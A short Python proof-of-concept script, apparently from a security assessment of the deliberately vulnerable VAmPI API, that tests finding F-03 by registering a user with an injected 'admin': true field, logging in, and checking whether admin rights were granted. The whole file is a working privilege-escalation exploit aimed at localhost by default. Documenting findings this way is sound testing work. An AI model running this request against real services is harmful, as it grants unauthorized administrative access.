"""Manual proof of concept for F-03: mass assignment on POST /users/v1/register.

Registers a new user with an extra "admin": true field and checks whether
the server accepts it.

Usage:
    python poc/mass_assignment_manual.py
"""

import os
import uuid

import requests

BASE_URL = os.environ.get("VAMPI_URL", "http://localhost:5000").rstrip("/")
TIMEOUT = 10


def main() -> None:
    username = f"attacker{uuid.uuid4().hex[:8]}"
    password = "pass123"

    # 1. Register a normal user, but add a field the client should never control
    register = requests.post(
        f"{BASE_URL}/users/v1/register",
        json={
            "username": username,
            "password": password,
            "email": f"{username}@mail.com",
            "admin": True,
        },
        timeout=TIMEOUT,
    )
    print("Register status:", register.status_code)
    print("Register response:", register.text)

    # 2. Log in as the new user
    login = requests.post(
        f"{BASE_URL}/users/v1/login",
        json={"username": username, "password": password},
        timeout=TIMEOUT,
    )
    headers = {"Authorization": f"Bearer {login.json()['auth_token']}"}

    # 3. Check the account's details: did we become an admin?
    me = requests.get(f"{BASE_URL}/me", headers=headers, timeout=TIMEOUT)
    print("Me status:", me.status_code)
    print("Me response:", me.text)


if __name__ == "__main__":
    main()
